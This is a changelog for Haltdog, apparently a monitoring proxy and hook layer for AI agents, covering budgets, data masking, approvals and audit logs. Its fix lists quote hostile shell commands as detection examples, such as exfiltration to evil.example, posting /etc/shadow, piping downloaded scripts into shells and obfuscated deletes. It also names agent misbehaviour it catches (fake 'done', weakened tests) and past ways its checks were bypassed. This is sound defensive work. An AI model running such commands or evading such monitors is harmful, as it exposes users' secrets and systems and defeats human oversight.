
- **The dashboard opens view only** (D4B1-P0-01, P0-02). Opening the page gave anything that sent browser headers a
  12-hour session that could change settings, and a script can fake those headers. A page now gets a view-only
  session, and only on this computer; a change asks you to unlock the browser once (`haltdog open` or the key).
  With `--lan`, a browser on another computer gets no session from the page.
- **A link to the dashboard from email, Telegram or Slack** opens a page with one link into the dashboard, instead
  of a silent 401 (D4B1-P1-05).
- **The Plan page shows the plans haltdog.com sells**: Free, Pro and Enterprise. Team is no longer offered, and
  Pro says one key covers up to 3 of your computers.

### Fixed

- **From the Day 4 test batch 2 (D4B2), P0:**
  - Trading tools named in camelCase or inside a namespace (`placeOrder`, `mcp__futu__submitOrder`,
    `ibkr:place_order`, `alpaca/sellStock`) need a person (X04), as `place_order` did; reading tools
    (`getOrderStatus`, `placeOrderPreview`) and hand-offs between agents stay fine (P0-01).
  - A pause, a paused agent, project or machine, and the panic button withdraw every call waiting for "Allow once";
    an Allow that crosses a pause is overruled and the call is not run (P0-02).
  - A crew whose agents hand work back and forth is seen by project, not per agent, so two agents bouncing one
    task are caught (C1, P0-04).
  - Hong Kong account numbers in all the banks' layouts, FPS IDs with Chinese labels, and e-wallets and virtual
    banks (PayMe, ZA Bank, Mox, WeLab, livi, Airstar, Fusion, Ant) count as bank details (P0-06).
  - A reply that makes a tool call is still read for fake "done" (S06) and promises (X07) (P0-07).
  - A compressed body (gzip, br) or one that isn't UTF-8 is refused while personal-ID checks are on, instead of
    passing unread (P0-08).
- **From the Day 4 test batch 2 (D4B2), P1 and P2:**
  - Prices for Groq's `llama-3.3-70b-versatile` and `qwen/qwen3-32b` (not yet checked against Groq's own page);
    seventeen more trading actions need a person (modify or cancel-replace an order, open a short, set leverage,
    margin borrow, exercise options, stake, bridge, rebalance) (P1-01, P1-02).
  - A broker answering HTTP 200 with an error inside (`"status": "rejected"`, `"retType": -1`) counts as a failed
    tool call; prices made up with `torch.randn()` or `np.random.default_rng()` are flagged (S05); "搞掂", "改好晒" and
    other Cantonese ways of saying done are read (S02) (P1-03).
  - Far below its budget (under half spent), a burst of calls waits up to 20 s for earlier calls to settle instead
    of being refused for their worst-case holds (P1-04).
  - A placeholder the model escaped for Markdown (`[HKID\_1]`) is restored (P1-05).
  - Images, PDFs and audio in a call can't be read for personal IDs: the task notes it once, or the call is refused
    with `personal_id_media: refuse` (Settings, `HALTDOG_PERSONAL_ID_MEDIA`) (P1-06).
  - Behind a reverse proxy with `HALTDOG_PUBLIC_URL`, an unlocked dashboard can save changes (every write was
    refused, as the browser's Origin is the public address); cookies are marked Secure when the proxy says
    `X-Forwarded-Proto: https` (P1-07).
  - Promises (X07) are read clause by clause, so "we've shipped it, but a refund isn't possible" is not one; promises
    in the passive ("a full refund has been issued"), in Malay, and in Cantonese (退咗錢俾你, 免單) are; a free warranty
    or trial is not a promise (P1-08).
  - `haltdog audit verify`: an export's end line is signed with this computer's audit key (`audit-key` in the data
    folder), so records cut from the end of a file and an end line written again to match are caught. On another
    computer, check it with `--head #SEQ:HASH` as Settings > Audit log shows it. A file without an end line, or
    with an unsigned one, fails unless `--allow-legacy` (files exported before 0.3.2) (P1-09).
  - A credential put back into a tool call's arguments is written escaped, so the call stays valid JSON; Bearer
    tokens with `+ / = % ~` (X API, Base64) are hidden whole (P1-10).
  - Cursor: a file read that needs a person is refused without telling the person to allow it, and `haltdog setup`
    adds the file-read hook to a hooks file written before it (P1-11).
  - `haltdog doctor` suggests `npx haltdog run` when Haltdog came through npx, and Ollama not running is a note
    (optional), not a warning with an error name (P2-01).
  - Savings tips take who charges less off-peak, and when, from the price table; the Plan page and the month
    statement read plan prices from one place (P2-02).
  - A BSB and account number next to an Australian bank's name (CommBank, NAB, Westpac, ANZ, Macquarie, Bendigo,
    Suncorp and others) count as bank details; a TFN typed across lines after its label is found (P2-03).
  - A key alone is refused as a credential leak (`x-haltdog-blocked: credential_leak`, X01), not as personal data;
    Settings shows a webhook's address with its path hidden (P2-04).
- **From the Day 4 test batch (D4B1):**
  - A pause made while the model was thinking before its first byte, or before a whole answer came back, was
    missed: the stops were noted when the first byte came. They are noted as the call is sent, and the wait for the
    provider is cut within 0.2 s (P1-01).
  - Near the total budget for all agents (B06), an agent whose calls had a cost went straight on beside new agents'
    first calls; it now waits for them too (P1-02).
  - Secrets in `NAME=value` lines (`.env` files, settings) went out in Protect: `AWS_SECRET_ACCESS_KEY=...`,
    `JWT_SECRET=...`, `INTERNAL_API_KEY=...`. A value whose name says it is a secret and that looks machine-made is
    now replaced, refused and masked like other keys (P1-06).
  - Prices: gpt-4.1-mini and gpt-4.1-nano have their own (they were costed as gpt-4.1); Claude 3 models carry their
    last published prices (claude-3-5-haiku looked eight times cheaper); a price guessed from a family name is
    marked estimated; OpenRouter's `:free` models cost nothing (P1-09).
  - The licence gate reads exact SPDX ids and expressions: `UNLICENSED`, "limited" and "permitted use" licences and
    unreadable ones no longer pass (P1-11).
  - `/as/<agent>/...` works under any Host name, such as Docker's (P1-12).
  - UK National Insurance numbers and IBANs written with dashes are found (P1-13). An agent's shell reading the
    whole audit export, or making a dashboard unlock link, is asked about (X10).
- **From the Day 4 test batch, second wave (D4B1):**
  - Each streamed chunk no longer starts a task of its own, and the upstream pool allows 500 connections with a
    5-second wait, so a few hundred agents streaming at once are not slowed by Haltdog (P1-03).
  - When the total budget for all agents runs out, Telegram says every agent was stopped and offers "➕ $10 to
    today's total"; the extra lasts the budget day, survives a restart, and a button pressed twice counts once
    (P1-04).
  - A model on this computer (Ollama and the like, which costs nothing) is not held by the budget rules B01, B05
    and B06 (P1-07).
  - An output cap goes to other services as `max_tokens` (only OpenAI and Azure get `max_completion_tokens`), and
    Haltdog only ever lowers a cap the agent set (P1-08).
  - The Pro package is checked with its own signing keys, apart from licence keys, and pip installs it with
    `--no-deps` (its one dependency, `cryptography`, from wheels only). The plan for signing it offline is in
    docs/pro-wheel-signing.md (P1-10).
  - Anthropic's 1-hour prompt cache writes are costed at twice the input price (P2-01).
  - A call paused while streaming ends with the agent's customer reply, if it has one, in a well-formed stream;
    refund promises in Cantonese ("回水", "退返", "俾返") are read by X07 (P2-02).
  - Turning on Pro with `offline` set no longer fetches anything; the key is kept for later (P2-03).
  - `POST /api/v1/join` needs the API key, or the LAN password from another computer on a `--lan` hub, so an agent
    can't add a made-up machine to the office. A rule set to "alert only" that the Claude Code hook finds is
    recorded as an alert and sent, not kept as Watch only (P2-04).
  - `scripts/benchmark_golden.py` writes a versioned JSON report of the golden set (caught, missed, false alarms,
    check time, by rule) that holds no case text; CI keeps it for each Python (P2-05).
- **"Tests pass" is checked against the last test run, not the last lint** (AUD-16). A lint, build or type check
  that passes after failing tests no longer makes S07 think the tests passed; each kind of run keeps its own
  result. S08 reads test edits without their comments, so `# assert total == 3` (or `//`, `/* */`) counts as an
  assertion taken out, and a skip or `assert True` only named in a comment is not reported.
- **`haltdog setup --undo` keeps every copy and never leaves half a file** (AUD-17). Copies made before an undo
  are kept under the file's own path, so two `settings.json` no longer overwrite each other, and two undos in one
  second get their own folders. Files are put back by writing a new file and swapping it in.
- **A trace collector that refuses Haltdog is not asked every two seconds** (D3-P1-04). Haltdog checks the
  collector once at start with an empty export; a 401, 403, 404 or 405 pauses trace export for a minute, doubling
  up to an hour, with one log line saying whether the key or the address is wrong. Spans wait meanwhile; an
  unreachable collector is not a refusal. On shutdown every waiting span is sent, not only the first 512 (D3B-P1-04).
- **Spans join the agent's own trace** (D3-P2-01). A call that carries a W3C `traceparent` header is exported in
  that trace, under that parent span, so Haltdog's model call shows up inside the agent's trace in your tracing tool.
- **A model on your own computer** (D3-P1-05). A spent dollar budget (an agent's, a project's, everyone's or a
  customer's) no longer refuses calls to a local model such as Ollama, which costs nothing. X09 does not refuse or
  stop a call whose model runs on this computer (127.0.0.1, `localhost`, the Docker host), as the identifier never
  leaves it (placeholders, when chosen, still apply); an Ollama on another computer is still checked. Offline mode turned on in the dashboard now also stops
  trace export to a collector on another computer at once, not only after a restart.
- **Telegram's ➕ $5 counts once** (D3-P1-06). Pressing "➕ $5 today" (or "➕ 10 steps") twice, or two presses
  arriving together, adds it once per alert; the alert's buttons then change to "✅ $5 added · resumed" so nobody
  presses it again. A later stop gets its own ➕.
- **A$ everywhere, and budgets that start again at your midnight** (D3-P1-07). With the currency set to AUD,
  refusals, rule findings, Telegram's /status and the Overview note show A$ like the dashboard does (budgets are
  still set in US$). Settings > Daily budgets start again at takes a time zone such as `Australia/Sydney`
  (`HALTDOG_TIMEZONE`): every daily budget then counts from local midnight and the messages say so; empty keeps
  midnight UTC.
- **More personal identifiers** (D3-P1-08). Choosing "replace each ID with a placeholder" turns X09 on by itself
  (it rewrites the call and never stops work, so it runs while the rest is Watch only). IBANs and UK National
  Insurance numbers are found in lower case too. An older 8-digit TFN next to its label and a 16-digit Individual
  Healthcare Identifier (IHI) are found and masked; "Acc", "Acc no." and "Acc num" count as account labels; a BSB and
  account number written without a label ("062-000 12345678") are masked in what Haltdog stores.
- **Joining a shared Haltdog needs its LAN password** (D3-P1-09). With `--lan`, another computer running
  `haltdog join` is asked for the password shown on the hub (`--password`, `HALTDOG_LAN_PASSWORD`, or a prompt), so
  something else on the network can no longer add itself as a machine. This computer is never asked.
- **Watch only covers the hook too** (D3-P1-09). In Watch only the Claude Code, Cursor and Copilot hook lets every
  command through, and what it would have asked about or blocked now shows on the dashboard as a watch-only finding
  (a one-line summary, never the command). With Postgres (`DATABASE_URL`) the hook follows the dashboard's mode,
  rule switches, guarded tools and allowed hosts through a copy Haltdog keeps in its data folder.
- **An audit export for one project** (D3-P1-09). `GET /api/v1/audit/export?project=NAME` keeps only the records
  that name the project, for a client's auditor. `haltdog audit verify` checks each record's own hash (the records of
  other projects are left out, so the links between them can't be followed) and says so.
- **A file without its end line is not passed** (D3-P2-02). `haltdog audit verify` no longer says OK when the end
  line is missing, since records cut from the end would not show. Files exported before 0.2 have none: check them
  with `--allow-no-end`.
- **Going direct when Haltdog hangs, and while an agent runs** (D3-P1-10). `haltdog env --fail-open` and
  `pick_base_url` now ask Haltdog's `/healthz` instead of only knocking on its port, so a Haltdog that hangs (or
  another program on its port) counts as down. `failopen.Switch` goes direct at once when a call can't connect to
  Haltdog (it was never sent, so nothing is sent twice) and back once it answers; its httpx transport keeps
  `X-Haltdog-*` names away from the provider.
- **Busy, not stuck** (D3-P1-10). A call waits at most 5 seconds for a free connection to the provider; then it is
  answered 503 with `Retry-After: 1` (an overloaded error for Anthropic clients), and the provider's health light
  does not count it.
- **Faster under load** (D3-P1-10). The request guard no longer copies every answer through a second task, and the
  placeholder tables no longer walk every task on every call: one worker takes about 60% more calls a second.
  `scripts/bench_overhead.py` measures it (100 agents at once; Haltdog's own checks P95 about 1.5 ms).
- **Usage counted for Ollama's OpenAI-style streams** (D3-P2-03). Streamed calls to `/ollama/v1/chat/completions`
  ask for the usage line too (hidden from the client unless it asked), so their tokens are exact.
- **Database addresses as hosts give them** (D3B-P1-03). `postgres://` and `postgresql://` addresses use asyncpg
  by themselves, `sqlite:///` uses aiosqlite. In Haltdog's container image, `DATABASE_URL` (as Render, Railway,
  Heroku and Fly set it) is used when `HALTDOG_DATABASE_URL` is not set; elsewhere it is not read, as it may belong
  to another app. Every SQLite connection now writes with `synchronous=NORMAL`, not only the first.
- **A taken port, said plainly** (D3B-P2-01). `haltdog run` says when Haltdog is already running there, or that
  another program holds the port, how to see which one, and which port to use instead. `doctor` says the same.
- **Container** (D3B-P2-02). The image stops on SIGTERM; `docker-compose.yml` runs it read-only with `/tmp` in
  memory and gives it 15 seconds to write its last calls. The licence check's `packaging` is a declared dev
  dependency.
- **Failures an API reports in its own answer** (D3B-P1-05). A tool result such as `{"code": -1, "msg": ...}`,
  `{"errcode": 40001}`, `{"success": false}`, `{"status": "error"}` or GraphQL `errors` counts as an error, so
  "done" right after one is reported (S04). When the agent says the tests pass after a failed test run, the surer
  S07 is reported instead of S04. Made-up data also covers `np.random.default_rng()` (S05).
- **Refunds and "冇問題"** (D3B-P1-06). "Don't refund anyone until I say" (未經我批准唔好退款) holds refunds;
  "冇問題", "沒問題" and "好，唔該" now count as a go-ahead (the "no" inside them stopped them before). Shop copy that
  says 詳見圖片 or 參數略 instead of the details is flagged as a placeholder (S06).
- **A budget wait is a 429** (D3B-P1-08). When only the calls already on their way would take an agent, project or
  everyone past a budget, the call is answered 429 with `Retry-After: 1` (a rate limit error for Anthropic clients),
  so SDKs send it again by themselves; a support bot's customer reply is kept for real stops. `x-haltdog-task`
  names a task like `x-haltdog-session`.
- **Order and invoice numbers are not phone numbers** (D3B-P1-09). `INV-2024-00012345`, `BR 12345678-000`,
  "order 10000001" and other numbers after an order, invoice, ticket or registration label are kept as they are in
  stored evidence; phone numbers are still masked.
- **Anthropic's 529 means overloaded** (D3B-P1-10): provider health counts it with rate limits, not as a server
  failure. The Plan page's lists come from one place in the code (`entitlements.PLAN_FEATURES`), with the same
  words as before.
- **Cards in Chinese, and share text that matches the card** (D3B-P1-07). Card text is wrapped by how wide it is,
  so Chinese and Japanese break between characters and stay on the card (the 3:4 card too), and a long agent
  description on the landscape card takes two lines instead of running off the edge. The weekly card's Share text
  gives the same 7 days as the card (it said "today"), and each caught-in-the-act card shares its own rule.
- **From a code review of this release's work:**
  - A model gateway on this computer (LiteLLM and the like on `localhost`) is no longer taken for a local model:
    X09 still refuses personal IDs there, since the gateway passes them on to a cloud model. Only Ollama, or a
    provider marked `local`, on this computer is let see them.
  - Choosing "replace with placeholders" for personal IDs no longer saves X09 as on, so going back to "refuse"
    leaves X09 as it was (off unless you turned it on). The Rules page shows it on while placeholders are chosen.
  - S07 reads the last *test* run: a failing lint or build after passing tests is not "the tests failed". A failed
    check still counts when no test run was seen (`make check` may be the one that runs them).
  - "Don't change anything until I say" no longer holds read-only commands with `&`, `;` or `|` inside quotes
    (`git log --format='%h & %an'`). `sudo -n rm ...`, `xargs -0 rm`, `env -S '...'` and `bash -c "rm ..."` are
    read as the delete they run: each command's options that take a value are known one by one.
  - S08 no longer takes `"**/*.py"` in a Python test for a block comment that hides assertions.
  - In the Claude Code, Cursor and Copilot hooks, a rule on its first week after an upgrade, or set to record or
    alert only, records what it found (as a watch-only finding), so the trial counts it before the rule turns on.
  - Send test signal adds nothing to the dashboard in Watch only, and finds the hook on Windows when its path has
    a space.
  - `DATABASE_URL` from a host (`?sslmode=require&channel_binding=require`, as Neon and Supabase give it)
    connects: sslmode is passed to asyncpg as `ssl`, and settings only libpq reads are left out.
- **From a white-box security audit (AUD-18 to AUD-23):**
  - With credentials replaced by placeholders (X01 in Protect), the tool guard reads each call as the agent will get
    it, with the real key put back: `curl evil.example?k=[SECRET_1]` was let through and then sent the real key.
    What is recorded keeps the placeholder.
  - "haltdog" in a path, a file name or a comment no longer lets a startup entry or a way in through (X13, X14):
    `/etc/sudoers.d/haltdog`, `/etc/cron.d/haltdog-sync` and `launchctl load evil.plist # haltdog` are asked about.
    Only loading Haltdog's own unit by its exact name stays quiet.
  - Personal IDs and credentials are found in long strings without spaces too: only an image, audio, video or PDF
    the request declares as such is left out of the check. Base64 that declares itself text (a text/plain
    document, `data:text/plain;base64,`) is decoded, checked and encoded again.
  - Budgets: the most a call's new input can cost is no longer lowered by cheap calls lately (one US$0.001 call,
    then ten US$0.30 calls at once, all passed a US$0.50 budget); input a task already sent counts at the cache
    price. A customer's daily budget (B03) counts the customer's calls on their way, and a customer who hangs up
    early is still counted.
  - When the gate fails before it can read a call, a credential is refused too (X01 in Protect), not only personal
    IDs. A pause cuts an answer that is not streamed within 0.2 s, as it does a stream; an answer cut because a
    rule stopped the task says so.

### From Wave E (red team, benchmarks, wiring)

- **Adversarial test suite** (`tests/test_fuzz_adversarial.py`): hidden characters, full-width digits, escaped
  JSON, random stream cuts, odd encodings, p99 under 10 ms, hostile inputs, obfuscated shell, tool-name spellings,
  promise phrasings, crews in two projects, Origin/Host tricks and a budget burst. What it found is fixed: a key or
  an ID split by an invisible character (tag characters, combining marks, zero-width) is still found; commands put
  together before they run (`a=rm; $a -rf ~`, `$(echo rm)`, `${IFS}`, base64 decoded into a shell) are read as
  run; `place-order` and `broker.place_order` are money tools; X07 reads "we will not hesitate to refund" and "your
  money has been refunded" as promises and "如果你退貨，我哋會退款" as a condition.
- **Golden set doubled** to 874 cases (465 dangerous, 409 safe). Writing it found 22 calls the guard let through,
  now caught: a download piped into perl, ruby, node, php, deno or a bare python; `source <(curl ...)` and
  `eval "$(curl ...)"`; Ruby `FileUtils.rm_rf(Dir.home)`; `> /etc/hosts`; `parted mklabel`, `cryptsetup luksErase`,
  `sfdisk --delete`; `git push --force --all`; `gh api -X DELETE repos/OWNER/NAME`; Django `flush --noinput`,
  Laravel `migrate:fresh --force`, `ALTER TABLE ... DROP COLUMN`; CloudFormation `delete-stack`; `helm uninstall`
  in production; `wget --post-file=/etc/shadow`; `gpg --export-secret-keys | curl`; `Set-ExecutionPolicy
  Unrestricted`. `curl ... | python3 -c '...json...'` (reading a download as data) is no longer refused.
- `scripts/benchmark_golden.py` reports precision and p99 and writes Markdown (`--md`); new
  `scripts/bench_concurrency.py` measures 1 to 125 agents at once, Panic during streams, a paused agent and a
  shared-budget burst. Reports are in `docs/benchmarks/`.
- **Windsurf** is wired by `haltdog setup` (Cascade hooks for commands, files it reads and MCP calls), checked by
  the self-check and the test signal, and taken out by `--undo`.

### From Wave F (coverage, events, sharing, evidence, policy)

- **What Haltdog covers** (R3-01). `haltdog doctor`, the dashboard home and `GET /api/v1/coverage` sort each agent
  tool into three columns: through Haltdog (every model call goes through the proxy), commands only (a hook checks
  its commands, file reads and MCP calls, but its model traffic does not pass Haltdog, such as Cursor's own chat and
  Composer) and not protected, each with what to do about it. `haltdog setup` says the same about Cursor when it
  wires it.
- **Security events for your SIEM** (R3-03, `security_events: true`, off by default). One event per refused call: a
  call kept from the provider (403, or 429 while calls finish), a command or file read a hook denied, and an answer
  cut off while it was coming in. Each says the rule, the disposition (blocked, denied, cut), the reason code, the
  agent, task, project and a masked one-line reason, never the prompt or the command. They go to
  `~/.haltdog/events/security-YYYYMMDD.jsonl` (UTC), to OTLP logs at your collector (Haltdog Pro) and as CEF over
  syslog UDP or TCP (`security_events_syslog: host:514`, Haltdog Enterprise). Offline mode writes the file only.
  `haltdog doctor` and `GET /api/v1/events/status` say where they go. Refused and cut calls are now ERROR spans in
  the trace export, with `haltdog.rule_id`, `haltdog.disposition` and `haltdog.reason`.
- **Share kit** (R3-02). Every report card, in all three sizes, ends with `npx haltdog`. Each card has **Copy post
  text**: words to paste next to it with numbers and the rule's name only, never an agent, project, task or client
  name (`GET /api/v1/reports/incident/{id}/post`, `post_text` in `/api/v1/reports/summary`). A README badge with
  the last 30 days' stops and savings: `GET /api/v1/reports/badge.svg` (Reports > Weekly summary). On Free, the
  first share shows the Pro note once; "Not now" on any Pro note now hides it for 14 days, "Don't show these" for
  good.
- **Evidence bundle** (R3-04). `haltdog audit bundle --days 30 --out FILE.zip`, Settings > Audit log > Evidence
  bundle, or `GET /api/v1/audit/export?format=bundle`: one ZIP with the audit log (CSV and JSON), `audit-head.json`
  (the last record, signed with this computer's audit key), `policy-snapshot.json` (no tokens or addresses),
  `summary.html`, `controls.md` (each control and where the bundle shows it; not a certification) and
  `manifest.json` (the SHA-256 of every file, signed). `haltdog audit verify FILE.zip` checks all of it, and
  `haltdog audit verify --head audit-head.json audit.csv` checks an export against a signed head.
- **Policy as code** (R3-05). `haltdog policy export` writes what Haltdog enforces (limits, lists, every rule's
  switch, each agent's own limits; no tokens or addresses) as JSON with a fingerprint, and `haltdog policy diff A B`
  says what changed, each change loosened, tightened or other (`live` for this computer's policy now;
  `--fail-on-loosened` exits 1 for a pull-request check). **Policy history** in the dashboard and
  `GET /api/v1/policy/timeline` list every change to settings, rules and agent limits from the hash-chained audit
  log, newest first, with who made it; read-only. `GET /api/v1/policy` gives the policy in force.
- **A simple home** (R3-01). The home shows the status light, a Panic button, the coverage map and today's stops and
  savings; Provider health, Report cards and API docs move under **Advanced view**, which is remembered.

## 0.3.1 (2026-12-24, not published: shipped in 0.3.2)

### Upgrade notes

- **Reading the API needs the key too** (D3-P0-01). Scripts and tools that read `GET /api/v1/...` must send the
  key in `data_dir/api-token` (`X-Haltdog-Token` or `Authorization: Bearer`), as writes already did. The dashboard
  keeps working on a session cookie; `/api/v1/hello` and `/api/v1/join` stay open for LAN discovery.
- **Pro installs only what haltdog.com signed** (D3-P1-02). The website must be deployed with or before this release,
  so its `/api/pro/download` answers carry the `x-haltdog-sha256` and `x-haltdog-signature` headers.

### Security

- **U02 holds survive a restart and a new name** (AUD-12). "Don't delete anything until I say" is saved with the
  settings, and the hold is found for the agent with no project, for the names a conversation started under and for
  the conversation itself, so another `x-haltdog-agent` or `x-haltdog-project` on the same conversation does not
  step round it. The shell commands it holds are read more closely: `git -C ../repo push`, a command after a lone
  `&` or inside `$(...)`, backticks or `<(...)`, `awk` running `system()` or writing a file, `sed` with `e` or `w`,
  `source`/`.`, and what `watch`, `xargs`, `timeout`, `nice` and `sudo -u` run.
- **Budgets hold with many calls at once** (AUD-13). A call on its way is set aside at its likely and its largest
  cost; near a budget the largest counts. A call that would pass the budget has its `max_tokens` lowered (never below
  1,024) or waits for calls in flight, so a day ends near the budget instead of 1.5 times over it. Chinese, Japanese
  and Korean prompts are costed at about a token a character. New agent names in one project (or under the total
  budget) send their first calls one at a time near the budget, as one new agent already did.
- **More ways to Haltdog's key file are asked about** (AUD-14): quotes the shell drops, folder and name apart,
  wildcards and whole-folder copies, `find`/`locate`, a moved data folder, and a browser the agent drives opening
  the dashboard. A private key (`~/.ssh/id_*`, cloud credentials) printed by `awk`, `sed`, `grep`, `python`, `node`,
  `openssl` or read through `< file` is asked about too. `haltdog setup` now registers Cursor's
  `beforeReadFile` hook, so Cursor cannot read such a file into the conversation; a Cursor connected by an earlier
  version gets it from the self-check by itself (undo takes it out).
- **A replaced number written another way is still replaced** (AUD-15): zero-width characters, full-width or
  non-breaking hyphens, en dashes and minus signs between the digits.
- **Reading the API needs the key** (D3-P0-01); pages never carry it. A browser gets a 12-hour HttpOnly,
  SameSite=Strict session cookie, accepted only from the dashboard's own pages; programs and other sites get none.
- **Personal IDs are checked even when a call could not be read** (D3-P0-02): with fail-open on and X09 in Protect,
  the request as sent is still checked and refused if it holds an identifier; 503 when Haltdog cannot tell.
- **In Protect, a credential in a call becomes a placeholder** (D3-P0-03): API keys, tokens, private keys and
  connection-string passwords the agent sends to the model are swapped for `[SECRET_1]`, `[SECRET_2]`... and put
  back in the answer.
- **Every call held for an OK is shown whole** (D3B-P0-01). Several orders in one answer are shown one by one
  ("Call 2 of 5"); a card too long for Telegram offers only Deny and a link, and an approval can't be given for a
  call the person could not see in full (409).
- **X04 asks before an agent trades** (D3B-P0-02): sell, liquidate, place/submit/create orders, market, limit and
  stop orders, closing or flattening positions, swaps. Quotes, previews, estimates and dry runs stay free.
- **HKID in lower case, with a dash or brackets** (D3B-P0-03), and one placeholder however it is written.
- **Hong Kong bank accounts** (3-6-3 near a bank name), Chinese labels such as 戶口號碼 / 帳號, and FPS ids (轉數快)
  are personal data (D3B-P0-04).
- **X07 catches promises it missed** (D3B-P0-05): "no return needed", "per our policy", "if you ... we'll refund",
  Chinese and Cantonese promises (退款已到賬, 我哋會退返全數俾你) and Asian currencies; hedged words before the verb still
  keep it quiet.
- **Agent ping-pong across a crew** (D3B-P0-06): CrewAI-style `delegate_work_to_coworker` / `ask_question_to_coworker`
  bouncing the same work between agents is counted across their conversations (warn at 4 same handovers or 6
  bounces in 10 minutes, stop at 6 / 10).
- **A total daily budget for all agents** (D3B-P0-07, rule B06, `global_daily_budget_usd`), so a new agent name
  doesn't start a fresh budget.
- **A pause cuts an answer while it streams in** (D3-P1-01): SSE and NDJSON streams are checked every 0.2 s and end
  with an error event; an exception in the stream guard no longer turns the guard off for the rest of the answer.
- **Pro is downloaded over HTTPS only and installed only when haltdog.com signed it** (D3-P1-02): Ed25519 signature
  over the wheel's name and SHA-256 (pure-Python RFC 8032 verifier, pinned key k1); redirects stay on HTTPS.
- **The Telegram bot token and webhook secrets never reach logs**, errors or the alert history (D3B-P1-01).

### Fixed

- **Prices** for gpt-4o and gpt-4o-mini (checked against OpenAI's price page on 2026-12-24); o1, o1-mini, o1-pro, o3,
  o3-mini, o3-pro, o4-mini, gemini-2.5-flash, deepseek-chat and deepseek-reasoner at their last published prices,
  marked as estimates (D3-P1-03).
- **Router names are priced as the model** (D3B-P1-02): `openrouter/openai/gpt-4o`, `anthropic/claude-3.5-sonnet`,
  `:free` variants and Bedrock region prefixes no longer fall back to a family price 10 to 35 times off; the savings
  tips use the same names, and the off-peak tip counts each model's own off-peak price.

### Tests and release

- The smoke kit (`scripts/smoke_test.py`) checks that the panic button cuts an answer still streaming in (about
  200 ms) and that `haltdog audit verify` names a changed row; `--all` runs every check, as CI does.
- Releases attach `sbom.cdx.json`, a CycloneDX 1.6 SBOM of the published wheel and its locked runtime packages, after
  the licence gate passes; PyPI publishing waits for it.

## 0.3.0 (2026-12-24)

### Added

- **`haltdog doctor` runs the self-check too** (read-only): the guard's test commands, and whether each agent
  `haltdog setup` connected still goes through Haltdog, with what to do when one does not.
- **Your earlier instruction (U02).** When you tell an agent to hold off until you say so ("don't delete
  anything until I say", "ask me before you push", "don't send it yet", "唔好刪住，等我確認先", "未經我同意不要發送"),
  Haltdog keeps that outside the conversation, for the agent and project, and asks you before a call it covers
  runs: a delete, a message sent, a push or deploy, a payment, a commit, or anything that changes something for
  "don't do anything until I say". An agent that compacts or summarises its conversation can lose such an
  instruction (an OpenClaw agent deleted an inbox that way); with the proxy the instruction stays with the agent,
  and the Claude Code hook reads it from the session's own transcript, which keeps every message after /compact.
  Your go-ahead typed at the agent's prompt ("go ahead", "yes, delete them", "做吧") ends it. A go-ahead sent through
  a chat app does not, as anyone can message the agent there; end it from the dashboard (Agents) instead. Reading
  (a SELECT through `execute_sql` too), tests and the agent's own notes are never held, the task is not stopped (the
  agent is told to ask you, and a held call does not count toward "stopped 3 times within an hour"), and the switch
  is in Settings > Protections.
- **Says the tests pass, but they failed (S07).** The agent's claim is checked against the output of the last test,
  build or lint run it made (pytest, Jest, Vitest, Mocha, Go, Cargo, npm and others), so a failed run followed by
  something else (`git status`) and "all tests pass" is reported. An alert, not a stop.
- **A daily budget per customer (B03)** for support bots that say who they are talking to (OpenAI `user` or
  `safety_identifier`, Anthropic `metadata.user_id`, `x-haltdog-user`). One customer who burns through it, by
  prompt abuse or a script, gets the bot's customer reply; the bot keeps answering everyone else and is not paused
  (these refusals do not count toward "stopped 3 times within an hour"). Set per agent, or for every agent with a
  customer reply with `customer_daily_budget_usd`; coding agents, which also send a user id, are not capped by it. Customer ids are kept only as hashes, in memory, so a restart starts their day again.
- **Self-check.** When it starts and every 6 hours, Haltdog checks that its guard still refuses what it must and
  that each agent `haltdog setup` connected on this computer (Claude Code, Codex, OpenClaw, Cursor, Copilot CLI)
  still goes through it. Something that stopped working (an address taken out, a hook removed, a settings file
  gone) is alerted once, and Settings > Self-check has **Connect again**. A hook naming a Haltdog program that has
  moved, which would let every command through unchecked, is pointed at this Haltdog by itself, and undo still
  takes it out. `GET/POST /api/v1/selfcheck`, `POST /api/v1/selfcheck/reconnect`; alert event `selfcheck.problem`.
- **Takes more power (X13) asks about three more ways in:** an SSH key written into `authorized_keys` from the
  shell (`echo … >> ~/.ssh/authorized_keys`, `tee -a`, a copy onto it; a key sent to another host over `ssh` stays
  fine), giving someone access to a GitHub repository or organisation through `gh api … PUT`, and a tool that
  changes the bank account payouts go to. Checked against the 33,520 tldr examples and 1,021 system scripts with no
  new alarms.
- **Add-ons can tighten limits for a while.** `wd.guard_adjusters` (called with each agent's guardrails as they
  are worked out) and `wd.timeout_adjusters` (the minutes an unanswered alert waits) let an add-on lower a budget
  or shorten the wait, for example at night. An adjuster that fails changes nothing.
- **The agent office shows an agent waiting for your go-ahead** after your earlier instruction held a call (U02),
  with your words, instead of "working".
- **Weakened the tests (S08).** An edit to a test file that skips tests (`@pytest.mark.skip`, `it.skip`, `xit`,
  `t.Skip`, `@Disabled`, `#[ignore]` and others), makes an assertion always hold (`assert True`,
  `expect(true).toBe(true)`) or takes assertions out is reported, as agents do this to make a run go green. Only
  what the edit adds or takes away is read, so tests already skipped in a project are never reported.

### Fixed

- A message that quotes the person ("…until I say.") no longer ends with a second full stop.
- The live demo's phone alert shows the same saving as the result above it.
- The Agents page and the agent office show your held instruction masked (phone numbers, emails, ids), as alerts do.
- Your earlier instruction is also read when said the other way round in Chinese ("我未講之前唔好 push",
  "我仲未批，唔好寄出"), and a Chinese go-ahead may name the action ("好，推送吧", "得，寄出去", "付款啦").
- "咪郁" and "咪再郁" stop a task like "停手" (U01); "咪做咗佢囉" and "你咪再做吖" ("just do it") do not.
- A go-ahead that names another action no longer ends your earlier instruction: "yes, push it" or "好，推送吧"
  while deleting is held keeps the delete held. A go-ahead that names nothing ("go ahead", "做吧") still ends it.
- Your earlier instruction also reads "hold off on deploying until I confirm", "you must not push without my
  approval", "Do not push. Wait for my review.", "I need to approve any push first" and "等我睇過先至好發", and no longer
  reads a permission ("you don't need to ask me before running tests") as one.
- "Says the tests pass" (S07) reads more ways of saying it ("the tests are all passing", "the test suite is
  green", "所有測試已通過", "测试全部通过", "全部測試都過咗") and not "not all tests pass" or "2 tests pass, 1 fails".
- **Alerts no longer call a held call a stop.** A call held by your earlier instruction (U02) or one customer over
  their daily budget (B03) does not stop the task, yet the Telegram alert said "Already stopped" and offered
  Resume, which changed nothing. It now says what happened and that the task goes on; for U02 it offers "Let it go
  ahead", as the dashboard does. Webhooks carry `held` (`instruction` or `customer`).
